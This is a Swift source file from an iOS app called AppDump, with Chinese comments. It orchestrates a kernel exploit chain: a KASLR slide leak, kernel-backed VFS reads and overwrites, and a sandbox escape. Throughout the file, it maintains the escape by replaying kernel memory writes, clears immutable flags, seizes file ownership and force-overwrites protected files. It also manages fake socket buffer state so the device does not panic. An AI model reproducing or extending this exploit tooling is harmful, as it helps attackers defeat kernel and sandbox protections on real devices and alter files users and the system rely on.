//
//  AppDumpmgr.swift
//  AppDump
//
//  Created by ruter on 23.03.26.
//

import Combine
import Foundation
import Darwin
import notify
import UIKit
import WebKit

private func clearImmutableForOverwriteIfNeeded(path: String) -> String? {
    let majorVersion = ProcessInfo.processInfo.operatingSystemVersion.majorVersion
    guard majorVersion == 16 else { return nil }

    let fm = FileManager.default
    guard let attributes = try? fm.attributesOfItem(atPath: path) else { return nil }

    var updates: [FileAttributeKey: Any] = [:]
    if (attributes[.immutable] as? NSNumber)?.boolValue == true {
        updates[.immutable] = false
    }
    if (attributes[.appendOnly] as? NSNumber)?.boolValue == true {
        updates[.appendOnly] = false
    }
    guard !updates.isEmpty else { return nil }

    do {
        try fm.setAttributes(updates, ofItemAtPath: path)
        return nil
    } catch {
        return "clear immutable failed: \(error.localizedDescription)"
    }
}

final class AppDumpmgr: ObservableObject {
    @Published var log: String = ""
    @Published var hasOffsets: Bool = false
    @Published var dsrunning: Bool = false
    @Published var dsready: Bool = false
    @Published var dsattempted: Bool = false
    @Published var dsfailed: Bool = false
    @Published var dsprogress: Double = 0.0
    @Published var kernbase: UInt64 = 0
    @Published var kernslide: UInt64 = 0
    
    
    @Published var vfsready: Bool = false
    @Published var vfsinitlog: String = ""
    @Published var vfsattempted: Bool = false
    @Published var vfsfailed: Bool = false
    @Published var vfsrunning: Bool = false
    @Published var vfsprogress: Double = 0.0
    @Published var sbxready: Bool = false
    @Published var sbxattempted: Bool = false
    @Published var sbxfailed: Bool = false
    @Published var sbxrunning: Bool = false
    
    @Published var showLogs: Bool = false
    
    static let shared = AppDumpmgr()
    init() {}

    func run(completion: ((Bool) -> Void)? = nil) {
        guard !dsrunning else { return }
        dsrunning = true
        dsready = false
        dsfailed = false
        dsattempted = true
        dsprogress = 0.0
        log = ""
        
        ds_set_log_callback { messageCStr in
            guard let messageCStr else { return }
            let message = String(cString: messageCStr)
            DispatchQueue.main.async {
                AppDumpmgr.shared.logmsg("(ds) \(message)")
            }
        }
        ds_set_progress_callback { progress in
            DispatchQueue.main.async {
                AppDumpmgr.shared.dsprogress = progress
            }
        }
        
        DispatchQueue.global(qos: .userInitiated).async { [weak self] in
            let result = ds_run()
            
            DispatchQueue.main.async {
                guard let self else { return }
                self.dsrunning = false
                let success = result == 0 && ds_is_ready()
                if success {
                    self.dsready = true
                    self.dsfailed = false
                    self.kernbase = ds_get_kernel_base()
                    self.kernslide = ds_get_kernel_slide()
                    self.logmsg("\n(ds) exploit success!")
                    self.logmsg(String(format: "(ds) kernel_base:  0x%llx", self.kernbase))
                    self.logmsg(String(format: "(ds) kernel_slide: 0x%llx\n", self.kernslide))
                    globallogger.log("(ds) exploit success!")
                    globallogger.log(String(format: "(ds) kernel_base:  0x%llx", self.kernbase))
                    globallogger.log(String(format: "(ds) kernel_slide: 0x%llx", self.kernslide))
                    globallogger.divider()
                } else {
                    self.dsfailed = true
                    self.logmsg("\nexploit failed.\n")
                    self.logmsg(self.failurehint(for: result))
                    globallogger.log("exploit failed.")
                    globallogger.log(self.failurehint(for: result))
                    globallogger.divider()
                }
                self.dsprogress = 1.0
                completion?(success)
            }
        }
    }
    
    /// ds_run() 的返回码 → 中文提示，避免用户只看到 “exploit failed.” 不知道下一步。
    private func failurehint(for result: Int32) -> String {
        switch result {
        case -14:
            return "(ds) 提示：本机硬件带 MTE（A19/M1 等宽 VA 设备），必须使用 socket carrier 通道；"
                 + "为避免内核 panic，已拒绝回退到 ANE 模型路径。请确认已被签名 profile 覆盖、"
                 + "重启后重试；日志中搜索 SOCKET_CARRIER 可看具体失败原因。"
        case -11:
            return "(ds) 提示：内核进程链表校验失败（PROC_FAIL）。请重启设备后重试。"
        case -12:
            return "(ds) 提示：KASLR slide 泄漏触发器不可用 / 上下文校验失败，见上方日志。"
        case -13:
            return "(ds) 提示：本构建没有可用的 KASLR 泄漏触发器（27.3+ 已修复）。"
        case -7:
            return "(ds) 提示：KASLR slide 投票不足/候选未通过校验，已主动停止（宽 VA 设备上用未验证的 slide 去读内核会让 aned 直接 panic）。重启后再试；日志里搜 SLIDE_WEAK_SUPPRESSED / slide pin 可看命中数。"
        case -2:
            return "(ds) 提示：没有当前设备/构建对应的已签名 profile。"
        case -99:
            return "(ds) 已取消。"
        default:
            return "(ds) 返回码 \(result)，详情见上方日志（也可查看 Documents/krw_libkrw.log）。"
        }
    }

    // 日志同样做成有界 + 合并：`log += ...` 是整串复制，几千行之后每次追加
    // 都要拷贝几 MB，主线程直接被拖死（点取消没反应就是这个原因）。
    private static let logCapacity = 100_000
    private var pendinglog = ""
    private var logflushscheduled = false

    func logmsg(_ message: String) {
        DispatchQueue.main.async {
            self.pendinglog += message + "\n"
            if self.pendinglog.count > 20_000 {
                self.flushlog()
            } else if !self.logflushscheduled {
                self.logflushscheduled = true
                DispatchQueue.main.asyncAfter(deadline: .now() + 0.2) { self.flushlog() }
            }
        }
        globallogger.log(message)
    }

    private func flushlog() {
        logflushscheduled = false
        guard !pendinglog.isEmpty else { return }
        var merged = log + pendinglog
        pendinglog = ""
        if merged.count > Self.logCapacity {
            merged = String(merged.suffix(Self.logCapacity))
            if let newline = merged.firstIndex(of: "\n") {
                merged = String(merged[merged.index(after: newline)...])
            }
        }
        log = merged
    }
    
    func vfsinit(completion: ((Bool) -> Void)? = nil) {
        guard dsready, hasOffsets, !vfsrunning else { return }
        vfs_setlogcallback(AppDumpmgr.vfslogcallback)
        vfs_setprogresscallback { progress in
            DispatchQueue.main.async {
                AppDumpmgr.shared.vfsprogress = progress
            }
        }
        vfsattempted = true
        vfsfailed = false
        vfsrunning = true
        vfsprogress = 0.0
        
        DispatchQueue.global(qos: .userInitiated).async { [weak self] in
            let r = vfs_init()
            DispatchQueue.main.async {
                guard let self = self else { return }
                self.vfsready = (r == 0 && vfs_isready())
                if self.vfsready {
                    self.vfsfailed = false
                    self.logmsg("\nvfs ready!\n")
                } else {
                    self.vfsfailed = true
                    self.logmsg("\nvfs init failed.\n")
                }
                self.vfsrunning = false
                self.vfsprogress = 1.0
                completion?(self.vfsready)
            }
        }
    }
    
    func sbxescape(completion: ((Bool) -> Void)? = nil) {
        guard dsready, hasOffsets, !sbxrunning else { return }
        sbxattempted = true
        sbxfailed = false
        sbxrunning = true
        
        sbx_setlogcallback(AppDumpmgr.sbxlogcallback)
        
        DispatchQueue.global(qos: .userInitiated).async { [weak self] in
            let r = sbx_escape(ds_get_our_proc())
            DispatchQueue.main.async {
                guard let self else { return }
                self.sbxready = (r == 0)
                if self.sbxready {
                    self.sbxfailed = false
                    self.logmsg("\nsandbox escape ready!\n")
                    // 逃逸成功后启动写权限守护。策略是易失的，内核会
                    // 把它覆盖回磁盘上的 profile；后台探针只重放策略那一次
                    // 内存写，不重跑漏洞链。
                    SandboxKeeper.shared.start()
                } else {
                    self.sbxfailed = true
                    self.logmsg("\nsandbox escape failed.\n")
                }
                self.sbxrunning = false
                completion?(self.sbxready)
            }
        }
    }
    
    private static let sbxlogcallback: @convention(c) (UnsafePointer<CChar>?) -> Void = { msg in
        guard let msg = msg else { return }
        let s = String(cString: msg)
        DispatchQueue.main.async {
            AppDumpmgr.shared.logmsg("(sbx) " + s)
        }
    }
    
    /// 图标/plist 探测时 vfs 会为每个候选路径刷一行，144 个应用能刷上万行，
    /// 这些纯噪音既不进界面也不进日志正文（文件日志由 globallogger 统一收）。
    private static let vfsnoise = [
        "'containers' not in ncache",
        "vfs_listdir resolvepath failed",
        "vfs_read open failed",
        " icon ",
    ]

    private static let vfslogcallback: @convention(c) (UnsafePointer<CChar>?) -> Void = { msg in
        guard let msg = msg else { return }
        let s = String(cString: msg)
        if vfsnoise.contains(where: { s.contains($0) }) { return }
        DispatchQueue.main.async {
            if AppDumpmgr.shared.vfsinitlog.count < 40_000 {
                AppDumpmgr.shared.vfsinitlog += "(vfs) " + s + "\n"
            }
            AppDumpmgr.shared.logmsg("(vfs) " + s)
        }
    }
    
    /// vfslistdir 的失败/成功日志：144 个应用逐个刷会淹掉日志正文，
    /// 所以只记前几次失败 + 累计次数，成功行不再逐条打印。
    static private(set) var vfslistdirFailures = 0
    static private(set) var vfslistdirSuccesses = 0

    func vfslistdir(path: String) -> [(name: String, isDir: Bool)]? {
        guard vfsready else {
            logmsg(" listdir: not ready (\(path))")
            return nil
        }
        var ptr: UnsafeMutablePointer<vfs_entry_t>?
        var count: Int32 = 0
        let r = vfs_listdir(path, &ptr, &count)
        guard r == 0, let entries = ptr else {
            AppDumpmgr.vfslistdirFailures += 1
            if AppDumpmgr.vfslistdirFailures <= 3 {
                logmsg(" listdir failed (\(path)) r=\(r)（同类失败之后只计数，不再逐条打印）")
            }
            return nil
        }
        defer { vfs_freelisting(entries) }
        
        var items: [(String, Bool)] = []
        for i in 0..<Int(count) {
            let e = entries[i]
            let name = withUnsafePointer(to: e.name) { p in
                p.withMemoryRebound(to: CChar.self, capacity: 256) { String(cString: $0) }
            }
            items.append((name, e.d_type == 4))
        }
        AppDumpmgr.vfslistdirSuccesses += 1
        return items.sorted { $0.0.lowercased() < $1.0.lowercased() }
    }
    
    func vfsread(path: String, maxSize: Int = 512 * 1024) -> Data? {
        guard vfsready else { return nil }
        let fsz = vfs_filesize(path)
        if fsz <= 0 { return nil }
        let toRead = min(Int(fsz), maxSize)
        var buf = [UInt8](repeating: 0, count: toRead)
        let n = vfs_read(path, &buf, toRead, 0)
        if n <= 0 { return nil }
        return Data(buf.prefix(Int(n)))
    }
    
    func vfssize(path: String) -> Int64 {
        guard vfsready else { return -1 }
        return vfs_filesize(path)
    }
    
    func vfsoverwritefromlocalpath(target: String, source: String) -> Bool {
        print("(vfs) target \(source) -> \(target)")
        
        guard vfsready else {
            print("(vfs) not ready")
            return false
        }
        
        guard FileManager.default.fileExists(atPath: source) else {
            print("(vfs) source file not found: \(source)")
            return false
        }
        
        let r = vfs_overwritefile(target, source)
        
        print("(vfs) vfs_overwritefile returned: \(r)")
        
        if r == 0 {
            print("(vfs) file overwritten")
        } else {
            print("(vfs) failed to overwrite file")
        }
        
        return r == 0
    }
    
    func vfsoverwritewithdata(target: String, data: Data) -> Bool {
        guard vfsready else { return false }
        let tmp = NSTemporaryDirectory() + "vfs_src_\(arc4random()).bin"
        do { try data.write(to: URL(fileURLWithPath: tmp)) } catch { return false }
        let ok = vfsoverwritefromlocalpath(target: target, source: tmp)
        try? FileManager.default.removeItem(atPath: tmp)
        return ok
    }
    
    private func sbxoverwrite(path: String, data: Data) -> (ok: Bool, message: String) {
        let immutableMessage = clearImmutableForOverwriteIfNeeded(path: path)
        // 容器里的属主（父目录要属于 mobile）
        // 与沙盒策略缺一个都写不进去，先补上再开文件。
        _ = WritePerm.ensureWriteAccess(path)

        var fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0o644)
        if fd == -1 {
            // 策略是易失的：上一次写可能刚好赶上内核重新推导策略。重放一次
            // 逃逸再试（失败 → 修属主 → 重试）。
            let firstErrno = errno
            if firstErrno == EACCES || firstErrno == EPERM {
                _ = SandboxKeeper.shared.restoreIfLost("文件操作")
                _ = WritePerm.kernelTakeOwnership(path)
                fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0o644)
            }
            if fd == -1 {
                let prefix = immutableMessage.map { "\($0), " } ?? ""
                return (false, "\(prefix)sbx open failed: errno=\(errno) \(String(cString: strerror(errno)))")
            }
        }
        defer { close(fd) }
        
        var total = 0
        let wroteAll = data.withUnsafeBytes { ptr -> Bool in
            guard let base = ptr.baseAddress else { return ptr.count == 0 }
            while total < ptr.count {
                let n = write(fd, base.advanced(by: total), ptr.count - total)
                if n <= 0 { return false }
                total += n
            }
            return true
        }
        
        if !wroteAll {
            return (false, "sbx write failed: errno=\(errno) \(String(cString: strerror(errno)))")
        }

        if ftruncate(fd, off_t(total)) != 0 {
            return (false, "sbx truncate failed: errno=\(errno) \(String(cString: strerror(errno)))")
        }

        // 真实落盘会让内核按磁盘 profile 重推 sandbox 策略，这里立刻补一次，
        // 否则接下来几秒内的任何操作都会 EPERM。
        SandboxKeeper.afterDiskWrite("写入文件")

        return (true, "ok (\(total) bytes)")
    }
    
    @discardableResult
    func AppDump_overwriteFile(target: String, source: String, fallback_vfs: Bool = true) -> (ok: Bool, message: String) {
        guard FileManager.default.fileExists(atPath: source) else {
            return (false, "source file not found: \(source)")
        }
        
        let result: (ok: Bool, message: String)
        if sbxready {
            do {
                let data = try Data(contentsOf: URL(fileURLWithPath: source))
                result = sbxoverwrite(path: target, data: data)
            } catch {
                result = (false, "sbx read source failed: \(error.localizedDescription)")
            }
        } else {
            result = (false, "sbx not ready")
        }
        
        if result.ok {
            return result
        }

        guard fallback_vfs else {
            return result
        }
        
        guard vfsready else {
            return (false, result.message + " | vfs not ready")
        }
        
        let ok = vfsoverwritefromlocalpath(target: target, source: source)
        return ok ? (true, "ok (vfs overwrite)") : (false, result.message + " | vfs overwrite failed")
    }
    
    @discardableResult
    func AppDump_overwriteFile(target: String, data: Data, fallback_vfs: Bool = true) -> (ok: Bool, message: String) {
        let result = sbxready ? sbxoverwrite(path: target, data: data) : (false, "sbx not ready")
        if result.0 {
            return result
        }

        guard fallback_vfs else {
            return result
        }
        
        guard vfsready else {
            return (false, result.1 + ", vfs not ready")
        }
        
        let ok = vfsoverwritewithdata(target: target, data: data)
        return ok ? (true, "vfs overwrite ok") : (false, result.1 + ", vfs overwrite failed")
    }
    
    // MARK: - 生命周期（防止 App 被挂起/杀掉后遗留内核状态导致 panic）

    /// 切后台 / 被切到后台前：恢复内核 socket queue 并关闭 carrier fd。
    /// 漏洞上下文（ANE 对象、slide 缓存）保留，回前台只重开 carrier，
    /// 不重跑 ds_run()。否则从多任务管理杀掉 App 时，带着指向本进程用户页
    /// 的 fake mbuf 的 socket 被内核关闭会走 sbflush panic。
    private var carrierSuspended = false

    func suspendForBackground(completion: @escaping () -> Void = {}) {
        // 漏洞还在跑的时候不动 carrier（初始化过程中的 socket 状态不能打断）
        // 同步完成：.inactive 之后系统可能立刻 SIGKILL，异步做来不及。
        // ds_suspend_carrier 只是恢复 socket queue + 关闭 fd，几笔写入，很快。
        if dsready && !dsrunning && !carrierSuspended {
            // Terminus runtime / MTE carrier：上游特意保持 carrier 活跃（ANE 后端
            // setup 后已释放，关了就无法在前台重建）。只销毁 RemoteCall 状态，
            // 不 suspend socket carrier。
            if ds_mte_carrier_only() != 0 || ds_terminus_runtime_ready() != 0 {
                logmsg("(lifecycle) background: Terminus/MTE runtime active; keeping socket carrier active")
            } else {
                ds_suspend_carrier()
                carrierSuspended = true
                logmsg("(lifecycle) background: carrier suspended（保留漏洞上下文）")
            }
        }
        completion()
    }

    func resumeAfterBackground() {
        guard dsready, carrierSuspended else { return }
        let rc = ds_resume_carrier()
        carrierSuspended = (rc != 0)
        logmsg("(lifecycle) foreground: carrier resume rc=\(rc)")
    }

    /// 进程即将退出（willTerminate / 手动退出）时同步收尾：
    /// 关闭 carrier（恢复 socket queue）、卸载 ANE 模型，避免遗留状态。
    func terminateForLifecycle() {
        ds_request_cancel()
        if dsready || dsattempted || carrierSuspended {
            ds_fini()
        }
        dsready = false
        carrierSuspended = false
    }
    
}
